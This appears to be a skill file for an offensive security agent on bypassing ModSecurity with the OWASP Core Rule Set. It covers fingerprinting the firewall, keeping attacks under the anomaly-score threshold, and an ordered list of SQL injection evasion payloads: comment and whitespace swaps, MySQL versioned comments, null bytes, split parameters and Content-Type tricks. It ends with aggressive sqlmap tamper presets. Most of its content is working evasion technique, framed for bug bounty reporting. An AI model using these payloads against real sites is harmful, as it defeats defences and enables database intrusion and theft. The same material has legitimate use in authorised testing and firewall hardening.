---
name: waf-modsecurity
description: ModSecurity (OWASP CRS) bypass — paranoia-level reasoning, versioned-comment gaps, rule-id targeted evasion (941100 XSS / 942100 SQLi / 932100 RCE), CTYPE/logdata inspection gaps, anomaly-score budgeting. Use on 403 with ModSecurity/AuditEngine body, Apache/Nginx + CRS, or `id "94xxxx"` leak in error page.
sources: owasp_crs_docs, hackerone_public, modsecurity_handbook, portswigger_research
report_count: 14
---

## Fingerprint

- Body: `ModSecurity`, `Atomicorp`, `OWASP CRS`, `id "94` rule leak.
- 403 on `'` alone but 200 on alphanumeric = CRS paranoia ≥1 active.
- `SecRuleEngine DetectionOnly` (response header timing normal + no block on obvious payload) = logging only → attack origin directly, note WAF as monitor-mode.

## Core principle: anomaly budget

CRS sums scores; block at threshold (default 5/10 by PL). Small payloads pass even if "detected". Strategy: SHORTEST payload that proves differential — `1 AND 1=1` vs `1=2` before any UNION; error-extract 1 value before full dump.

## Evasion set (ordered)

1. `/**/` + `%09` whitespace swap (breaks `union select` regex with single space).
2. MySQL versioned comments `/*!50000UNION*//*!50000SELECT*/` (+ `modsecurityversioned` sqlmap tamper).
3. Null-byte-ish `%00` before keyword (backend truncates, CRS regex doesn't) — verify backend differential, MySQL-only.
4. `BETWEEN/LIKE/IN` instead of `=`/`>`; `CHAR()`/`0x` hex instead of quoted strings.
5. Split across params: `id=1'/*` + `&x=*/UNION SELECT...` if backend concatenates (log-format queries).
6. `Content-Type: text/plain` on POST — CRS JSON parser rules (920120 etc.) only fire on `application/json`.

## sqlmap presets

```
--tamper=modsecurityversioned,modsecurityzeroversioned,space2comment,between
--tamper=versionedkeywords,randomcase --level=5 --risk=3
```

## Evidence

SOLID = blocked sample (403 + rule id e.g. 942100) vs passed tampered sample with backend differential. Quote the rule id — triagers love it.
